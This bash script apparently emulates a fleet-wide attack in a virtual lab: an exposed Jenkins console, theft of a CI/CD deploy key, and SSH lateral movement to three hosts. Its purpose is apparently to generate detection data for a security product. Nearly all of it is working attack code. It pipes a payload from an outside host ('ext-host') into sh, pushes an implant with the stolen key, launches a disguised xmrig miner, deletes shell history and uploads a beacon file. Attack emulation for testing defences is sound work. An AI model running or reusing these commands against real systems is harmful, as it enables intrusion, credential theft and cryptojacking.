#!/usr/bin/env bash
# Scenario C: exposed Jenkins pipeline on ci-build01 (unauthenticated Script console) -> theft of
#             the CI/CD deploy key -> the same implant as Scenario A (nodeupd) is pushed to
#             dev-ws01, web-prod01 and db-prod01 via SSH -> disguised cryptocurrency mining + defense
#             evasion + simultaneous C2 beacon on all 4 machines. Designed so that Attack Discovery groups
#             a single "fleet-wide" attack with the same malware across the whole fleet.
# Usage: ./08_attack_cicd_cryptominer.sh [fast]   (fast = short waits between phases)
set -uo pipefail; export COPYFILE_DISABLE=1
cd "$(dirname "$0")"
W=${1:-normal}; nap() { [ "$W" = fast ] && sleep 20 || sleep "$1"; }
log() { printf '\033[1;33m[%s] %s\033[0m\n' "$(date +%T)" "$*"; }
X() { local vm=$1; shift; multipass exec "$vm" -- sudo bash -c "$*"$'\n'true; }
task() { # task <host> <script>  -> publish task on fake C2 (reaches a host whose nodeupd RAT is polling)
  local id="#id:$(date +%s%N)"; printf '%s\n%s\n' "$id" "$2" > /tmp/.aztask
  multipass transfer /tmp/.aztask az-attacker:/tmp/.aztask
  X az-attacker "mv /tmp/.aztask /opt/c2/tasks/$1"; log "task -> $1"; }

log "Preparing the C2 on ext-host"
./lib_c2.sh

log "Seeding the legitimate CI/CD deploy key (ci-build01 -> fleet) and the pipeline inventory"
# The key lives in the jenkins home (not in /root): both jenkins itself and root can read it,
# whichever user the implant ends up running as on ci-build01.
X az-ci-build01 'mkdir -p /home/jenkins/.ssh && chmod 700 /home/jenkins/.ssh; [ -f /home/jenkins/.ssh/id_deploy ] || ssh-keygen -q -t ed25519 -N "" -C "cicd-deploy@ci-build01" -f /home/jenkins/.ssh/id_deploy
chown -R jenkins:jenkins /home/jenkins/.ssh; chmod 600 /home/jenkins/.ssh/id_deploy
mkdir -p /opt/cicd; cat > /opt/cicd/inventory.ini <<INV
[dev]
dev-ws01 ansible_user=mgarcia
[web]
web-prod01 ansible_user=deploy
[db]
db-prod01 ansible_user=dbadmin
INV'
PUB=$(multipass exec az-ci-build01 -- sudo cat /home/jenkins/.ssh/id_deploy.pub)
X az-dev-ws01 "mkdir -p /home/mgarcia/.ssh && chmod 700 /home/mgarcia/.ssh; grep -qF '$PUB' /home/mgarcia/.ssh/authorized_keys 2>/dev/null || echo '$PUB' >> /home/mgarcia/.ssh/authorized_keys; chown -R mgarcia:mgarcia /home/mgarcia/.ssh; chmod 600 /home/mgarcia/.ssh/authorized_keys"
X az-web-prod01 "mkdir -p /home/deploy/.ssh && chmod 700 /home/deploy/.ssh; grep -qF '$PUB' /home/deploy/.ssh/authorized_keys 2>/dev/null || echo '$PUB' >> /home/deploy/.ssh/authorized_keys; chown -R deploy:deploy /home/deploy/.ssh; chmod 600 /home/deploy/.ssh/authorized_keys"
X az-db-prod01 "id dbadmin >/dev/null 2>&1 || useradd -m -s /bin/bash dbadmin; echo 'dbadmin ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/90-dbadmin; mkdir -p /home/dbadmin/.ssh && chmod 700 /home/dbadmin/.ssh; grep -qF '$PUB' /home/dbadmin/.ssh/authorized_keys 2>/dev/null || echo '$PUB' >> /home/dbadmin/.ssh/authorized_keys; chown -R dbadmin:dbadmin /home/dbadmin/.ssh; chmod 600 /home/dbadmin/.ssh/authorized_keys"

log "PHASE 1 - RCE on ci-build01 via the unauthenticated Jenkins Script console + reconnaissance"
X az-ci-build01 'id; hostname; uname -a; curl -s -o /dev/null -w "jenkins script console: %{http_code}\n" http://localhost:8080/script 2>/dev/null; cat /etc/passwd | tail -5; sudo -n -l 2>&1; find /var/lib/jenkins -maxdepth 2 -iname "credentials.xml" 2>/dev/null; ps aux --sort=-%cpu | head -20'
nap 60

log "PHASE 2 - Theft of the CI/CD deploy key and implant deployment (same RAT as Scenario A)"
X az-ci-build01 'cat /home/jenkins/.ssh/id_deploy 2>/dev/null; cat /opt/cicd/inventory.ini 2>/dev/null; pgrep -f "[.]nodeupd[.]py" >/dev/null || curl --retry 5 --retry-delay 3 --retry-connrefused -fsSL http://ext-host:8080/p/s.sh | sh'
nap 60

log "PHASE 3 - Malicious pipeline push to the whole fleet (dev-ws01, web-prod01, db-prod01) with the stolen key"
task ci-build01 'for h in dev-ws01:mgarcia web-prod01:deploy db-prod01:dbadmin; do host=${h%%:*}; user=${h##*:}; ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes -i /home/jenkins/.ssh/id_deploy "$user@$host" "pgrep -f \"[.]nodeupd[.]py\" >/dev/null || curl --retry 5 --retry-delay 3 --retry-connrefused -fsSL http://ext-host:8080/p/s.sh | sh" & done; wait'
nap 150

log "PHASE 4 - Disguised cryptocurrency mining + defense evasion + simultaneous C2 beacon on the 4 machines"
MINE='D=~/.cache/.node-gyp; [ -d "$D" ] || D=/root/.cache/.node-gyp; pgrep -f "[x]mrig" >/dev/null || { cp -L "$D/nodeupd" "$D/xmrig" 2>/dev/null; curl --retry 5 --retry-delay 3 --retry-connrefused -fsSL http://ext-host:8080/p/minerstub.py -o "$D/.xmrig.py"; nohup timeout 600 "$D/xmrig" "$D/.xmrig.py" 600 >/dev/null 2>&1 & disown; }; unset HISTFILE; rm -f ~/.bash_history; ln -sf /dev/null ~/.bash_history 2>/dev/null; H=$(hostname); (id; hostname; uptime; ps aux --sort=-%cpu | head -8) > /tmp/.sysinfo-$H.txt; curl -s --retry 5 --retry-delay 3 --retry-connrefused -T /tmp/.sysinfo-$H.txt http://ext-host:8080/u/beacon-$H.txt; rm -f /tmp/.sysinfo-$H.txt'
for h in ci-build01 dev-ws01 web-prod01 db-prod01; do task "$h" "$MINE"; nap 3; done
nap 90
log "Scenario C completed. Mining: multipass exec az-dev-ws01 -- ps aux | grep xmrig ; loot on ext-host: multipass exec az-attacker -- ls -la /opt/c2/loot"
